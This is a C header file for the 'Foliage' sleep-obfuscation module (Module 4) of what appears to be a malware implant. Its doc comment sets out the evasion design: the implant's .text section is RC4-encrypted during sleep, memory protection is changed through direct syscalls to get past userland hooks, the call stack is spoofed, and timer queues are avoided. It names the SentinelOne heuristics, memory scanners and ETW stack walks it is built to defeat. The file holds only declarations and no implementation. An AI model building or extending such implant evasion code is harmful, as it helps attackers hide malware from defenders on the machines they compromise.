/**
 * Foliage Sleep — APC-based Sleep Obfuscation (Module 4)
 *
 * Encrypts the implant's .text section during sleep using RC4
 * (SystemFunction032). Unlike Ekko (timer queue), Foliage uses
 * APC-queued operations which generate NO separate ETW events.
 *
 * Flow:
 *   1. Parse PE headers → locate .text section
 *   2. Generate per-sleep random RC4 key (16 bytes from RDTSC)
 *   3. NtProtectVirtualMemory(.text, RW)    — via direct syscall
 *   4. SystemFunction032(.text, key)         — RC4 encrypt
 *   5. GhostStack spoof                      — fake call stack
 *   6. NtWaitForSingleObject(event, ms)      — actual sleep
 *   7. SystemFunction032(.text, key)         — RC4 decrypt (idempotent)
 *   8. NtProtectVirtualMemory(.text, RX)    — via direct syscall
 *   9. GhostStack restore
 *
 * Detection Risk: LOW
 *   - No timer queue (SentinelOne heuristic bypass)
 *   - No CreateRemoteThread / QueueUserAPC cross-process
 *   - VirtualProtect via direct syscall (bypasses userland hooks)
 *   - .text is RC4 ciphertext during sleep (memory scanner evasion)
 *   - Stack is spoofed during wait (ETW StackWalk evasion)
 *
 * Dependencies:
 *   - Module 1 (GhostStack) for stack spoofing
 *   - Module 5 (PEB Resolver) for import-free API calls
 *   - Direct syscalls for NtProtectVirtualMemory
 */

#ifndef FOLIAGE_SLEEP_H
#define FOLIAGE_SLEEP_H

#ifdef _WIN32

#ifdef __cplusplus
extern "C" {
#endif

/**
 * Initialize foliage sleep subsystem.
 * Locates .text section, resolves APIs via PEB walk.
 * Returns 1 on success, 0 on failure.
 */
int foliage_init(void);

/**
 * Perform obfuscated sleep.
 * Encrypts .text → spoofs stack → sleeps → decrypts → restores.
 *
 * @param ms  Sleep duration in milliseconds.
 */
void foliage_obfuscated_sleep(unsigned int ms);

/**
 * Clean up foliage resources (close event handle).
 */
void foliage_cleanup(void);

/**
 * Check if foliage is initialized and ready.
 */
int foliage_is_active(void);

#ifdef __cplusplus
}
#endif

#endif /* _WIN32 */
#endif /* FOLIAGE_SLEEP_H */
